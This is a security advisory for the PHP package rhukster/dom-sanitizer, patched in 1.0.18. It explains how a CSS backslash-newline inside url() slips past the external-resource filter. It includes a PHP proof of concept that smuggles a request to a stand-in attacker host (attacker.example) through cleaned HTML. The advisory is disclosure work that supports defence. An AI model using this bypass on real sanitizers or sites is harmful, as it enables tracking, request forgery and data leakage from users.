---
title: url()/@import external-resource filter bypassed by a CSS backslash-newline line continuation
summary: A backslash and a newline inside a CSS url() hide the address from DOMSanitizer, so cleaned HTML can still make your browser fetch an attacker's URL, to track you or leak data.
ghsa: GHSA-94fv-h7hv-365q
repo: rhukster/dom-sanitizer
severity: medium
cwes: [CWE-79]
kind: filter-bypass
ecosystem: packagist
packages:
  - { name: rhukster/dom-sanitizer, affected: '<= 1.0.17', patched: 1.0.18 }
fixes:
  - https://github.com/rhukster/dom-sanitizer/commit/47888d28e45f5dd13ff8c804f3bb20f543a23842
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: rhukster, role: remediation_developer }
timeline:
  - { date: 2026-09-22, event: reported }
  - { date: 2026-09-27, event: patched }
  - { date: 2026-09-27, event: released, note: 1.0.18 }
  - { date: 2026-09-28, event: published }
links:
  - { label: 1.0.18 release notes, url: 'https://github.com/rhukster/dom-sanitizer/releases/tag/1.0.18' }
---

## Summary

DOMSanitizer blocks CSS that would load an external resource by normalising CSS escapes and then matching `url(...)` and `@import` against a scheme list. `normalizeCss()` decodes hex escapes (`\68` becomes `h`) and single-character escapes (`\X` becomes `X`), but its decoding regex deliberately skips a backslash followed by a newline: `\r`, `\n` and `\f` are excluded from the character class. In CSS, a backslash immediately followed by a newline inside a string is a line continuation, and the browser removes both characters. So `url("\<newline>http://evil/x")` is left untouched by the sanitizer, its scheme stays hidden from the `url()` check, and the declaration survives, while the browser reads it as `url("http://evil/x")` and fetches the resource.

This is the same class as GHSA-93vf-569f-22cq, GHSA-cjfg-j8jp-5xvc and GHSA-ww22-4mqv-x5w3 (external references surviving the CSS filter), through an escape form the normaliser does not handle.

## Proof of concept

Against the published package (`composer require rhukster/dom-sanitizer:1.0.17`):

```php
$bs = "\\";
$nl = "\n";   // a raw newline
$in = '<style>*{background:url("' . $bs . $nl . 'http://attacker.example/x.png")}</style>';
echo (new DOMSanitizer(DOMSanitizer::HTML))->sanitize($in);
```

Output keeps the style block intact:

```
<style>*{background:url("\
http://attacker.example/x.png")}</style>
```

The same URL without the `\<newline>` is stripped (the whole element is removed), and a hex-escaped scheme (`\68ttp://...`) is stripped too, so the filter works normally: only the line continuation evades it. Loading the output in Chrome fetches `http://attacker.example/x.png`. An inline `style` attribute goes through the same `hasDangerousStyleContent()` check and is affected identically.

## Impact

An application that relies on DOMSanitizer to clean user-supplied HTML or SVG can be made to load an attacker-chosen external resource: data exfiltration through CSS, request forgery to internal hosts, or tracking. No non-default options are needed.

## Suggested fix

In `normalizeCss()`, treat a backslash followed by a newline (`\n`, `\r`, `\f`, and `\r\n`) as a line continuation and remove both characters before the scheme checks run, matching the browser.
